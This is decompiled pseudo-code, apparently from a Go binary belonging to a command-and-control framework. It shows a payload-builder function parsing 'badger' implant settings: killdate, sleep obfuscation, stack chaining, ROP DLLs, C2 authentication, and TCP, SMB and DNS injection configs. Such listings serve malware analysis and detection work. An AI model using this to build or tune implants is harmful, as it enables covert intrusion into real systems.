  v311 = v47;
  v312 = v48;
  v416 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "killdate", 8);
  if ( v416._1 != 0 )
  {
    if ( *(RTYPE **)v416._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v416._0, &RTYPE_string, &`RTYPE_interface {}`);
    v481 = time.Parse(
             "02 Jan 06 15:04 MST",
             19,
             **(_QWORD **)(v416._0 + 8LL),
             *(_QWORD *)(*(_QWORD *)(v416._0 + 8LL) + 8LL));
    v265 = v481._1;
    if ( v481._3 != 0 )
    {
      v72 = v358;
      v73 = v277;
      v74 = v320;
      wall = v321.wall;
    }
    else
    {
      v374 = v481._0;
      v375 = v481._1;
      v376 = (time.Location *)v481._2;
      if ( v481._0 < 0 )
      {
        v375 = ((unsigned __int64)(2LL * v481._0) >> 31) + 0xDD7B17F80LL;
        v374 &= 0x3FFFFFFFu;
      }
      v72 = v358;
      v376 = v358;
      wall = v374;
      v74 = v375;
      v371 = v481._0;
      v372 = v481._1;
      v373 = v481._2;
      if ( v481._0 < 0 )
        v265 = ((unsigned __int64)(2LL * v481._0) >> 31) + 0xDD7B17F80LL;
      v73 = v265 - 0xE7791F700LL;
    }
  }
  else
  {
    v72 = v358;
    v74 = v320;
    v73 = v277;
    wall = v321.wall;
  }
  v310 = v73;
  v76 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v76 != 0 )
  {
    v309 = v74;
    v308 = wall;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v76);
    v72 = v358;
    wall = v308;
    v74 = v309;
  }
  v482.wall = wall;
  v482.ext = v74;
  v482.loc = v72;
  v411.str = (uint8 *)"01-02-2006 15:04:05";
  v411.len = 19;
  v417 = time.Time.Format(v482, v411);
  v77 = ((__int64 (__golang *)(char *, const char *, __int64, uint8 *, __int64, void *, __int64))runtime.concatstring3)(
          v326,
          "Using badger killdate '",
          23,
          v417.str,
          v417.len,
          &unk_910A60,
          1);
  main.verbosity_logger(v77);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v418 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "stomp", 5);
  if ( v418._1 != 0 )
  {
    if ( *(RTYPE **)v418._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v418._0, &RTYPE_string, &`RTYPE_interface {}`);
    v78 = *(__int64 **)(v418._0 + 8LL);
    v79 = *v78;
    v80 = v78[1];
  }
  else
  {
    v80 = 0;
    v79 = 0;
  }
  v291 = v80;
  v347 = v79;
  v419 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "exec_method", 11);
  if ( v419._1 != 0 )
  {
    if ( *(RTYPE **)v419._0 == &RTYPE_string )
    {
      v81 = *(_QWORD *)(v419._0 + 8LL);
      if ( *(_QWORD *)(v81 + 8) != 8 )
        goto LABEL_141;
      v82 = *(_QWORD **)v81;
      switch ( *v82 )
      {
        case 0x302D646165726854LL:
          v83 = 0;
          break;
        case 0x312D646165726854LL:
          v83 = 1;
          break;
        case 0x6E6F6974636E7546LL:
          v83 = 2;
          break;
        default:
LABEL_141:
          v83 = 0;
          break;
      }
    }
    else
    {
      v83 = 0;
    }
  }
  else
  {
    v83 = 0;
  }
  v279 = v83;
  v420 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "entrypoint", 10);
  if ( v420._1 != 0 )
  {
    if ( *(RTYPE **)v420._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v420._0, &RTYPE_string, &`RTYPE_interface {}`);
    v84 = *(__int64 **)(v420._0 + 8LL);
    v85 = *v84;
    v86 = v84[1];
  }
  else
  {
    v86 = 0;
    v85 = 0;
  }
  v281 = v86;
  v337 = v85;
  v421 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "entrypoint_offset", 17);
  LOBYTE(v256) = v421._1;
  if ( v421._1 != 0 )
  {
    if ( *(RTYPE **)v421._0 == &RTYPE_string )
    {
      v87 = *(__int64 **)(v421._0 + 8LL);
      v88 = *v87;
      v89 = v87[1];
    }
    else
    {
      v89 = 0;
      v88 = 0;
    }
    if ( *(RTYPE **)v421._0 == &RTYPE_string )
    {
      if ( v89 < 2 )
        runtime.panicSliceB(2, v256);
      v463 = strconv.ParseInt(v88 + (((__int64)(2 - v89) >> 63) & 2uLL), v89 - 2, 16, 64);
      v266 = v463._0;
      if ( v463._1 != 0 )
        v266 = 0;
    }
    else
    {
      v266 = 0;
    }
  }
  else
  {
    v266 = 0;
  }
  v280 = v266;
  v422 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "rop_dll", 7);
  if ( v422._1 != 0 )
  {
    if ( *(RTYPE **)v422._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v422._0, &RTYPE_string, &`RTYPE_interface {}`);
    v90 = *(__int64 **)(v422._0 + 8LL);
    v91 = *v90;
    v92 = v90[1];
  }
  else
  {
    v92 = 0;
    v91 = 0;
  }
  v295 = v92;
  v351 = v91;
  v423 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "stack_chain", 11);
  if ( v423._1 != 0 )
  {
    if ( *(RTYPE **)v423._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v423._0, &RTYPE_string, &`RTYPE_interface {}`);
    v93 = *(__int64 **)(v423._0 + 8LL);
    v94 = *v93;
    v95 = v93[1];
  }
  else
  {
    v95 = 0;
    v94 = 0;
  }
  v292 = v95;
  v348 = v94;
  v424 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "c2_auth", 7);
  if ( v424._1 != 0 )
  {
    if ( *(RTYPE **)v424._0 == &RTYPE_string )
    {
      v96 = *(__int64 **)(v424._0 + 8LL);
      v97 = v96[1];
      v98 = *v96;
    }
    else
    {
      v97 = 0;
      v98 = 0;
    }
  }
  else
  {
    v97 = 0;
    v98 = 0;
  }
  v356 = v98;
  v307 = v97;
  v355 = qword_B59780;
  v304 = qword_B59788;
  v425 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "obfsleep", 8);
  if ( v425._1 != 0 )
  {
    if ( *(RTYPE **)v425._0 == &RTYPE_string )
    {
      v99 = *(__int64 **)(v425._0 + 8LL);
      v100 = v99[1];
      v101 = *v99;
      if ( v100 == 3 && *(_WORD *)v101 == 20545 && *(_BYTE *)(v101 + 2) == 67 )
      {
        v102 = 0;
        goto LABEL_188;
      }
      if ( v100 != 9 )
        goto LABEL_185;
      if ( *(_QWORD *)v101 == 0x2D676E696C6F6F50LL && *(_BYTE *)(v101 + 8) == 48 )
      {
        v102 = 1;
        goto LABEL_188;
      }
      if ( *(_QWORD *)v101 == 0x2D676E696C6F6F50LL && *(_BYTE *)(v101 + 8) == 49 )
        v102 = 2;
      else
LABEL_185:
        v102 = 0;
    }
    else
    {
      v102 = 0;
    }
  }
  else
  {
    v102 = 0;
  }
LABEL_188:
  v300 = v102;
  v426 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "data_encoding", 13);
  if ( v426._1 != 0 )
  {
    if ( *(RTYPE **)v426._0 == &RTYPE_string )
    {
      v103 = *(__int64 **)(v426._0 + 8LL);
      v104 = v103[1];
      v105 = *v103;
      if ( v104 != 6 )
        goto LABEL_199;
      if ( *(_DWORD *)v105 == 1702060354 && *(_WORD *)(v105 + 4) == 13366 )
      {
        v106 = 0;
        goto LABEL_204;
      }
      if ( *(_DWORD *)v105 == 1702060354 && *(_WORD *)(v105 + 4) == 12851 )
      {
        v106 = 1;
      }
      else
      {
LABEL_199:
        if ( v104 == 3 && *(_WORD *)v105 == 25928 && *(_BYTE *)(v105 + 2) == 120 )
          v106 = 2;
        else
          v106 = 0;
      }
    }
    else
    {
      v106 = 0;
    }
  }
  else
  {
    v106 = 0;
  }
LABEL_204:
  if ( v298 == 3 )
  {
    if ( *(_WORD *)v353 == 20292 )
    {
      if ( *(_BYTE *)(v353 + 2) == 72 )
      {
LABEL_212:
        v106 = 2;
        goto LABEL_213;
      }
      v107 = v298 == 3;
    }
    else
    {
      v107 = v298 == 3;
    }
    if ( v107 && *(_WORD *)v353 == 20036 && *(_BYTE *)(v353 + 2) == 83 )
      goto LABEL_212;
  }
LABEL_213:
  v306 = v106;
  v427 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "sleep", 5);
  if ( v427._1 != 0 )
  {
    v108 = *(double **)(v427._0 + 8LL);
    if ( *(RTYPE **)v427._0 == &RTYPE_float64 )
      v109 = *v108;
    else
      v109 = 0.0;
    if ( *(RTYPE **)v427._0 == &RTYPE_float64 )
    {
      v110 = (__int64)v109;
    }
    else
    {
      if ( *(RTYPE **)v427._0 != &RTYPE_int )
        runtime.panicdottypeE(*(_QWORD *)v427._0, &RTYPE_int, &`RTYPE_interface {}`);
      v110 = *(_QWORD *)v108;
    }
  }
  else
  {
    v110 = 60;
  }
  v299 = v110;
  v428 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "jitter", 6);
  if ( v428._1 != 0 )
  {
    v111 = *(double **)(v428._0 + 8LL);
    if ( *(RTYPE **)v428._0 == &RTYPE_float64 )
      v112 = *v111;
    else
      v112 = 0.0;
    if ( *(RTYPE **)v428._0 == &RTYPE_float64 )
    {
      v113 = (__int64)v112;
    }
    else
    {
      if ( *(RTYPE **)v428._0 != &RTYPE_int )
        runtime.panicdottypeE(*(_QWORD *)v428._0, &RTYPE_int, &`RTYPE_interface {}`);
      v113 = *(_QWORD *)v111;
    }
  }
  else
  {
    v113 = 40;
  }
  v303 = v113;
  v429 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "delay_exec", 10);
  if ( v429._1 != 0 )
  {
    v114 = *(double **)(v429._0 + 8LL);
    if ( *(RTYPE **)v429._0 == &RTYPE_float64 )
      v115 = *v114;
    else
      v115 = 0.0;
    if ( *(RTYPE **)v429._0 == &RTYPE_float64 )
    {
      v116 = (__int64)v115;
    }
    else
    {
      if ( *(RTYPE **)v429._0 != &RTYPE_int )
        runtime.panicdottypeE(*(_QWORD *)v429._0, &RTYPE_int, &`RTYPE_interface {}`);
      v116 = *(_QWORD *)v114;
    }
  }
  else
  {
    v116 = 0;
  }
  v305 = v116;
  v430 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "mutate_data_method", 18);
  v117 = *(_QWORD *)(v430._0 + 8LL);
  if ( v430._1 == 0 )
  {
    v118 = 0;
    v119 = 0;
    v120 = 0;
    v121 = 0;
    goto LABEL_295;
  }
  v285 = *(RTYPE **)v430._0;
  v342 = v117;
  v431 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "mutate_data_file", 16);
  v122 = *(_QWORD **)(v431._0 + 8LL);
  v123 = *(RTYPE **)v431._0;
  if ( v431._1 == 0 )
  {
    v118 = 0;
    v119 = 0;
    v120 = 0;
    v121 = 0;
    goto LABEL_295;
  }
  v286 = *(RTYPE **)v431._0;
  v343 = v122;
  v124 = v285;
  v125 = v285 == &RTYPE_string;
  if ( v285 == &RTYPE_string )
  {
    if ( (unsigned __int8)runtime.efaceeq(v285, v342, &off_910E00) != 0 )
    {
      v126 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v126 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v126);
      `p_[17]uint8` = (`[17]uint8` *)runtime.newobject(&`RTYPE_[17]uint8`);
      qmemcpy(`p_[17]uint8`, "mutate_data_is_na", sizeof(`[17]uint8`));
      v271 = 0;
      v369 = `p_[17]uint8`;
      *(_QWORD *)&v370 = 17;
      *((_QWORD *)&v370 + 1) = 17;
      v366 = 0;
      v365 = 0;
      *(_OWORD *)result._9 = 0;
      v276 = 0;
      result._9[2] = 0;
      *(_OWORD *)&result._9[3] = 0;
      *(_OWORD *)&result._9[5] = 0;
      result._9[7] = 0;
      result._9[8] = 0;
      *(_OWORD *)&result._9[9] = 0;
      *(_OWORD *)&result._9[11] = 0;
      *(_OWORD *)&result._9[13] = 0;
      result._8 = 0;
      result._0 = 0;
      result._6 = 0;
      result._4 = 0;
      result._1 = v369;
      result._2 = 17;
      result._7 = 0;
      result._5 = 0;
      result._3 = 17;
      return result;
    }
    v125 = v285 == &RTYPE_string;
    v123 = v286;
    v122 = v343;
    v124 = v285;
  }
  if ( v125 )
  {
    v128 = runtime.efaceeq(v124, v342, &off_910E10);
    v122 = v343;
    v124 = v285;
    v127 = v128;
    v123 = v286;
  }
  else
  {
    v127 = 0;
  }
  if ( v127 != 0 )
  {
    v129 = 1;
  }
  else if ( v124 == &RTYPE_string )
  {
    v130 = runtime.efaceeq(v124, v342, &off_910E20);
    v122 = v343;
    v129 = v130;
    v123 = v286;
  }
  else
  {
    v129 = 0;
  }
  if ( v129 == 0 )
  {
    v233 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v233 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v233);
    `p_[26]uint8` = (`[26]uint8` *)runtime.newobject(&`RTYPE_[26]uint8`);
    qmemcpy(`p_[26]uint8`, "invalid_mutate_data_method", sizeof(`[26]uint8`));
    v271 = 0;
    v369 = `p_[26]uint8`;
    *(_QWORD *)&v370 = 26;
    *((_QWORD *)&v370 + 1) = 26;
    v366 = 0;
    v365 = 0;
    *(_OWORD *)result._9 = 0;
    v276 = 0;
    result._9[2] = 0;
    *(_OWORD *)&result._9[3] = 0;
    *(_OWORD *)&result._9[5] = 0;
    result._9[7] = 0;
    result._9[8] = 0;
    *(_OWORD *)&result._9[9] = 0;
    *(_OWORD *)&result._9[11] = 0;
    *(_OWORD *)&result._9[13] = 0;
    result._8 = 0;
    result._0 = 0;
    result._6 = 0;
    result._4 = 0;
    result._1 = v369;
    result._7 = 0;
    result._5 = 0;
    result._2 = 26;
    result._3 = 26;
    return result;
  }
  if ( v123 != &RTYPE_string )
    runtime.panicdottypeE(v123, &RTYPE_string, &`RTYPE_interface {}`);
  v464 = os.OpenFile(*v122, v122[1], 0, 0);
  if ( v464._1 != 0 )
  {
    v131 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v131 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v131);
    `p_[30]uint8` = (`[30]uint8` *)runtime.newobject(&`RTYPE_[30]uint8`);
    qmemcpy(`p_[30]uint8`, "error_opening_mutate_data_file", sizeof(`[30]uint8`));
    v271 = 0;
    v369 = `p_[30]uint8`;
    *(_QWORD *)&v370 = 30;
    *((_QWORD *)&v370 + 1) = 30;
    v366 = 0;
    v365 = 0;
    *(_OWORD *)result._9 = 0;
    v276 = 0;
    result._9[2] = 0;
    *(_OWORD *)&result._9[3] = 0;
    *(_OWORD *)&result._9[5] = 0;
    result._9[7] = 0;
    result._9[8] = 0;
    *(_OWORD *)&result._9[9] = 0;
    *(_OWORD *)&result._9[11] = 0;
    *(_OWORD *)&result._9[13] = 0;
    result._8 = 0;
    result._0 = 0;
    result._6 = 0;
    result._4 = 0;
    result._1 = v369;
    result._7 = 0;
    result._5 = 0;
    result._2 = 30;
    result._3 = 30;
    return result;
  }
  v367[0] = main.payload_arg_builder.func1;
  v367[1] = v464._0;
  v385 = (void (**)(void))v367;
  v275 = 1;
  All = io.ReadAll(`go.itab.*os.File,*io.Reader`, v464._0);
  if ( All._3 != 0 )
  {
    v407 = (`[30]uint8` *)runtime.newobject(&`RTYPE_[30]uint8`);
    qmemcpy(v407, "error_reading_mutate_data_file", sizeof(`[30]uint8`));
    v271 = 0;
    v369 = v407;
    *(_QWORD *)&v370 = 30;
    *((_QWORD *)&v370 + 1) = 30;
    v366 = 0;
    v365 = 0;
    *(_OWORD *)result._9 = 0;
    v276 = 0;
    result._9[2] = 0;
    *(_OWORD *)&result._9[3] = 0;
    *(_OWORD *)&result._9[5] = 0;
    result._9[7] = 0;
    result._9[8] = 0;
    *(_OWORD *)&result._9[9] = 0;
    *(_OWORD *)&result._9[11] = 0;
    *(_OWORD *)&result._9[13] = 0;
    v275 = 0;
    (*v385)();
    result._8 = v276;
    result._0 = v271;
    result._6 = v365;
    result._4 = v366;
    result._1 = v369;
    result._7 = *((_QWORD *)&v365 + 1);
    result._5 = *((_QWORD *)&v366 + 1);
    result._3 = *((_QWORD *)&v370 + 1);
    result._2 = v370;
    return result;
  }
  v132 = ((__int64 (__golang *)(`*encoding/base64.Encoding`, _QWORD, _QWORD, _QWORD))`encoding/base64.(*Encoding).EncodeToString`)(
           qword_B59300,
           All._0,
           All._1,
           All._2);
  if ( v285 == &RTYPE_string )
  {
    v302 = v133;
    v354 = v132;
    if ( (unsigned __int8)runtime.efaceeq(v285, v342, &off_910E10) != 0 )
    {
      if ( v393 == 3 )
      {
        if ( *(_WORD *)v391 == 14456 && *(_BYTE *)(v391 + 2) == 54 )
        {
          v136 = (void **)runtime.growslice(1, &RTYPE_string);
          v136[1] = &unk_7;
          if ( dword_B89DB0 != 0 )
          {
            v138 = *v136;
            v135 = runtime.gcWriteBarrier1();
            *v135 = v138;
          }
          *v136 = "_coffee";
          v139 = v136;
          v140 = 1;
        }
        else if ( *(_WORD *)v391 == 13944 )
        {
          if ( *(_BYTE *)(v391 + 2) == 52 )
          {
            v141 = (void **)runtime.growslice(1, &RTYPE_string);
            v141[1] = &unk_6;
            if ( dword_B89DB0 != 0 )
            {
              v142 = *v141;
              v135 = runtime.gcWriteBarrier1();
              *v135 = v142;
            }
            *v141 = "coffee";
            v139 = v141;
            v140 = 1;
          }
          else
          {
            v137 = 0;
            v140 = 0;
            v139 = nullptr;
          }
        }
        else
        {
          v137 = 0;
          v140 = 0;
          v139 = nullptr;
        }
      }
      else
      {
        v137 = 0;
        v140 = 0;
        v139 = nullptr;
      }
      v143 = v140 + qword_B4FB98;
      if ( v137 < v140 + qword_B4FB98 )
      {
        v317 = v140 + qword_B4FB98;
        v145 = runtime.growslice(qword_B4FB98, &RTYPE_string);
        v143 = v146;
        v139 = (void **)v145;
        v144 = v317;
      }
      else
      {
        v144 = v140 + qword_B4FB98;
      }
      v315 = v137;
      v314 = v143;
      v361 = v139;
      v147 = v144 - qword_B4FB98;
      v148 = (_DWORD)v139 + (((__int64)(v147 - v137) >> 63) & (16 * v147));
      runtime.typedslicecopy(
        (unsigned int)&RTYPE_string,
        v148,
        v143 - v147,
        (_DWORD)off_B4FB90,
        qword_B4FB98,
        v148,
        v143 - v147,
        v134,
        (_DWORD)v135,
        v269);
      v465 = strings.Join(v361, v314, v315, &unk_910A68, 1);
      v132 = ((__int64 (__golang *)(char *, _QWORD, _QWORD, void *, __int64, __int64, __int64))runtime.concatstring3)(
               v325,
               v465._0,
               v465._1,
               &unk_910A68,
               1,
               v354,
               v302);
      v149 = 0;
      goto LABEL_287;
    }
    v132 = v354;
    v133 = v302;
  }
  v149 = 1;
LABEL_287:
  v302 = v133;
  v354 = v132;
  v301 = v149;
  v150 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v150 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v150);
  v151 = *v343;
  v152 = v343[1];
  v368 = 0;
  v153 = runtime.convTstring(v151, v152);
  *(_QWORD *)&v368 = &RTYPE_string;
  *((_QWORD *)&v368 + 1) = v153;
  v432 = fmt.Sprintf("Using mutate_data_method '%s'", 29, &v368, 1, 1);
  v317 = v432._1;
  v363 = (uint8 *)v432._0;
  v406 = (`struct { F uintptr; .autotmp_472 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_472 string }`);
  v406->.F = (uintptr)main.payload_arg_builder.func2;
  v406->.autotmp_472.len = v317;
  if ( dword_B89DB0 != 0 )
  {
    v155 = runtime.gcWriteBarrier1();
    v154 = v363;
    *v155 = v363;
  }
  else
  {
    v154 = v363;
  }
  v406->.autotmp_472.str = v154;
  runtime.newproc(v406);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v118 = 1;
  v119 = v302;
  v120 = v301;
  v121 = v354;
LABEL_295:
  v273 = v118;
  if ( v298 == 4 )
  {
    v156 = v353;
    if ( *(_DWORD *)v353 == 1347703880 )
      goto LABEL_307;
    v157 = v298 == 3;
  }
  else
  {
    v157 = v298 == 3;
    v156 = v353;
  }
  if ( !v157 )
    goto LABEL_420;
  if ( *(_WORD *)v156 != 20292 )
  {
    v158 = v298 == 3;
LABEL_304:
    if ( v158 )
    {
      if ( *(_WORD *)v156 == 20036 )
      {
        if ( *(_BYTE *)(v156 + 2) == 83 )
          goto LABEL_307;
        v207 = v298 == 3;
      }
      else
      {
        v207 = v298 == 3;
      }
      if ( v207 )
      {
        if ( *(_WORD *)v156 == 17236 )
        {
          if ( *(_BYTE *)(v156 + 2) == 80 )
          {
            v380 = 0;
            memset(v381, 0, sizeof(v381));
            v454 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "host", 4);
            if ( v454._1 != 0 && *(RTYPE **)v454._0 == &RTYPE_string )
            {
              v209 = *(__int64 **)(v454._0 + 8LL);
              v210 = v209[1];
              v211 = *v209;
              v381[4] = v211;
              v381[5] = v210;
              if ( v210 == 9 && *(_QWORD *)v211 == 0x736F686C61636F6CLL && *(_BYTE *)(v211 + 8) == 116 )
              {
                v381[4] = (__int64)"127.0.0.1";
                v381[5] = 9;
              }
            }
            v455 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "port", 4);
            if ( v455._1 != 0 )
            {
              v212 = &RTYPE_string;
              if ( *(RTYPE **)v455._0 == &RTYPE_string )
                v381[3] = strconv.Atoi(**(_QWORD **)(v455._0 + 8LL), *(_QWORD *)(*(_QWORD *)(v455._0 + 8LL) + 8LL));
            }
            v380 = v300;
            v381[0] = v299;
            v381[1] = v303;
            v381[2] = v305;
            v381[6] = v356;
            v381[7] = v307;
            v381[8] = v355;
            v381[9] = v304;
            v470 = main.build_tcp_config(
                     v395,
                     v397,
                     v399,
                     v274,
                     v216,
                     (__int64)v212,
                     v213,
                     v214,
                     v215,
                     v300,
                     v299,
                     v303,
                     v305,
                     v381[3],
                     v381[4],
                     v381[5],
                     v356,
                     v307,
                     v355,
                     v304);
            v352 = (void *)v470._0;
            v296 = v470._1;
            v297 = v470._2;
            v409 = strconv.FormatInt(v381[3], 10);
            v217 = runtime.concatstring5(
                     0,
                     (unsigned int)&unk_84BFCF,
                     2,
                     v381[4],
                     v381[5],
                     (unsigned int)&unk_90EFD8,
                     1,
                     v409._0,
                     v409._1,
                     (__int64)&unk_90EFE8,
                     1);
            if ( a13 == 11 || a13 == 12 || a13 == 13 || a13 == 14 )
            {
              v219 = 14;
              v220 = "inject_tcp_min";
            }
            else
            {
              v219 = 10;
              v220 = "inject_tcp";
            }
            if ( a13 == 15 || a13 == 16 || a13 == 17 || a13 == 18 )
            {
              v219 = 14;
              v220 = "inject_tcp_net";
            }
            goto LABEL_491;
          }
          v208 = v298 == 3;
        }
        else
        {
          v208 = v298 == 3;
        }
        if ( v208 && *(_WORD *)v156 == 19795 && *(_BYTE *)(v156 + 2) == 66 )
        {
          memset(v379, 0, sizeof(v379));
          v456 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "smb_pipe", 8);
          if ( v456._1 != 0 )
          {
            v227 = &RTYPE_string;
            if ( *(RTYPE **)v456._0 == &RTYPE_string )
            {
              v231 = *(__int64 **)(v456._0 + 8LL);
              v227 = (RTYPE *)v231[1];
              v379[4] = *v231;
              v379[5] = (__int64)v227;
            }
          }
          v379[0] = v300;
          v379[1] = v299;
          v379[2] = v303;
          v379[3] = v305;
          v379[6] = v356;
          v379[7] = v307;
          v379[8] = v355;
          v379[9] = v304;
          v471 = main.build_smb_config(
                   v395,
                   v397,
                   v399,
                   v274,
                   v232,
                   (__int64)v227,
                   v228,
                   v229,
                   v230,
                   v300,
                   v299,
                   v303,
                   v305,
                   v379[4],
                   v379[5],
                   v356,
                   v307,
                   v355,
                   v304);
          v352 = (void *)v471._0;
          v296 = v471._1;
          v297 = v471._2;
          v217 = ((__int64 (__golang *)(_QWORD, void *, __int64, __int64, __int64, void *, __int64))runtime.concatstring3)(
                   0,
                   &unk_84BFCF,
                   2,
                   v379[4],
                   v379[5],
                   &unk_90EFE8,
                   1);
          if ( a13 == 11 || a13 == 12 || a13 == 13 || a13 == 14 )
          {
            v219 = 14;
            v220 = "inject_smb_min";
          }
          else
          {
            v219 = 10;
            v220 = "inject_smb";
          }
          if ( a13 == 15 || a13 == 16 || a13 == 17 || a13 == 18 )
          {
            v219 = 14;
            v220 = "inject_smb_net";
          }
          goto LABEL_491;
        }
      }
    }
LABEL_420:
    v218 = 0;
    v221 = 0;
    v222 = 0;
    v223 = 0;
    v224 = nullptr;
    v225 = 0;
    v226 = nullptr;
LABEL_449:
    v235 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v235 != 0 )
    {
      v278 = v225;
      v336 = v226;
      v316 = v218;
      v362 = v223;
      v297 = v221;
      v296 = v222;
      v352 = v224;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v235);
      v118 = v273;
      v221 = v297;
      v222 = v296;
      v218 = v316;
      v223 = v362;
      v224 = v352;
      v225 = v278;
      v226 = v336;
    }
    v271 = 1;
    v369 = v224;
    v370 = __PAIR128__(v221, v222);
    *(_QWORD *)&v366 = v223;
    *((_QWORD *)&v366 + 1) = v218;
    *(_QWORD *)&v365 = v226;
    *((_QWORD *)&v365 + 1) = v225;
    result._9[0] = v347;
    result._9[1] = v291;
    v276 = v310;
    result._9[2] = v312;
    result._9[3] = v360;
    result._9[4] = v313;
    result._9[5] = v359;
    result._9[6] = v311;
    result._9[7] = v279;
    result._9[8] = v280;
    result._9[9] = v337;
    result._9[10] = v281;
    result._9[11] = v351;
    result._9[12] = v295;
    result._9[13] = v348;
    result._9[14] = v292;
    if ( (v118 & 1) != 0 )
    {
      v275 = v118 & 0xFE;
      (*v385)();
    }
    result._8 = v276;
    result._0 = v271;
    result._6 = v365;
    result._4 = v366;
    result._1 = v369;
    result._5 = *((_QWORD *)&v366 + 1);
    result._2 = v370;
    result._7 = *((_QWORD *)&v365 + 1);
    result._3 = *((_QWORD *)&v370 + 1);
    return result;
  }
  if ( *(_BYTE *)(v156 + 2) != 72 )
  {
    v158 = v298 == 3;
    goto LABEL_304;
  }
LABEL_307:
  v383 = 0;
  memset(v384, 0, sizeof(v384));
  v384[4]._0 = 100;
  v384[19] = (_2__QWORDs)xmmword_B59760;
  v384[0]._0 = v300;
  v384[0]._1 = v306;
  v384[1]._0 = v120;
  v384[2]._1 = v299;
  v384[3]._0 = v303;
  v384[3]._1 = v305;
  v384[6]._0 = v121;
  v384[6]._1 = v119;
  v384[22]._0 = v356;
  v384[22]._1 = v307;
  v384[23]._0 = v355;
  v384[23]._1 = v304;
  v433 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "dns_interval", 12);
  if ( v433._1 != 0 )
  {
    v159 = *(double **)(v433._0 + 8LL);
    if ( *(RTYPE **)v433._0 == &RTYPE_float64 )
      v160 = *v159;
    else
      v160 = 0.0;
    if ( *(RTYPE **)v433._0 == &RTYPE_float64 )
    {
      v384[4]._0 = (__int64)v160;
    }
    else
    {
      if ( *(RTYPE **)v433._0 != &RTYPE_int )
        runtime.panicdottypeE(*(_QWORD *)v433._0, &RTYPE_int, &`RTYPE_interface {}`);
      *(double *)&v384[4]._0 = *v159;
    }
  }
  v434 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "prepend", 7);
  if ( v434._1 != 0 )
  {
    if ( *(RTYPE **)v434._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v434._0, &RTYPE_string, &`RTYPE_interface {}`);
    v161 = *(__int64 **)(v434._0 + 8LL);
    v162 = *v161;
    v163 = v161[1];
    v384[14]._0 = v162;
    v384[14]._1 = v163;
  }
  v435 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "append", 6);
  if ( v435._1 != 0 )
  {
    if ( *(RTYPE **)v435._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v435._0, &RTYPE_string, &`RTYPE_interface {}`);
    v164 = *(__int64 **)(v435._0 + 8LL);
    v165 = *v164;
    v166 = v164[1];
    v384[15]._0 = v165;
    v384[15]._1 = v166;
  }
  v436 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "prepend_response", 16);
  if ( v436._1 != 0 )
  {
    if ( *(RTYPE **)v436._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v436._0, &RTYPE_string, &`RTYPE_interface {}`);
    v167 = *(__int64 **)(v436._0 + 8LL);
    v168 = *v167;
    v169 = v167[1];
    v384[16]._0 = v168;
    v384[16]._1 = v169;
  }
  v437 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "append_response", 15);
  if ( v437._1 != 0 )
  {
    if ( *(RTYPE **)v437._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v437._0, &RTYPE_string, &`RTYPE_interface {}`);
    v170 = *(__int64 **)(v437._0 + 8LL);
    v171 = *v170;
    v172 = v170[1];
    v384[17]._0 = v171;
    v384[17]._1 = v172;
  }
